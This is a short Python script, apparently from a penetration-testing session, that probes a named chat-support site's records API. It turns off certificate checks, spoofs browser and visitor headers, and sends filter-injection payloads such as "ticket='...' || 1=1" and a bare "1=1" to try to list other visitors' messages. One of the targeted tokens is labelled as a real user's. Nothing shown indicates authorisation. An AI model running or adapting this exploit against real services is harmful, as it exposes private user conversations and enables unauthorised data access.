import datetime, http.client, json, ssl, time, urllib.parse
BASE="txzxkf.com"; V1="wvnj5nfobf3u6j2"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
def req(method,path,visitor=V1,timeout=25):
    h={"Accept":"application/json","User-Agent":UA,"Origin":"https://txzxkf.com","Referer":"https://txzxkf.com/chat/"}
    if visitor: h.update({"x-rcs-visitor":visitor,"x-rcs-client":"web","x-rcs-gate":"","x-rcs-epoch":"50"})
    c=http.client.HTTPSConnection(BASE,443,timeout=timeout,context=CTX); c.request(method,path,headers=h)
    r=c.getresponse(); raw=r.read(); st=r.status; c.close(); time.sleep(0.7); return st, raw
out={"ts":datetime.datetime.now(datetime.timezone.utc).isoformat(),"tests":[]}
T1="gupwc8nxd7y87t1"; T2="93gfmexo7i1099s"; REAL="vnaed37xbly3hro"
tests=[
 ("msg_baseline_T1","ticket='%s'"%T1),
 ("msg_baseline_T2","ticket='%s'"%T2),
 ("msg_or_T1","ticket='%s' || 1=1"%T1),
 ("msg_or_T2","ticket='%s' || 1=1"%T2),
 ("msg_or_real","ticket='%s' || 1=1"%REAL),
 ("msg_neq_T1","ticket!='%s'"%T1),
 ("msg_only_or","1=1"),
]
for tag,f in tests:
    p="/api/collections/messages/records?perPage=20&filter="+urllib.parse.quote(f)
    st,raw=req("GET",p)
    try: j=json.loads(raw)
    except Exception: j=raw.decode("utf-8","replace")[:300]
    rec={"tag":tag,"filter":f,"status":st,"resp":j if not isinstance(j,dict) else {k:j.get(k) for k in ("totalItems","items","message","code","page","perPage") if k in j}}
    out["tests"].append(rec)
    print(json.dumps(rec,ensure_ascii=False)[:800])
json.dump(out,open("/tmp/phase8_msg_recheck.json","w",encoding="utf-8"),ensure_ascii=False,indent=1)
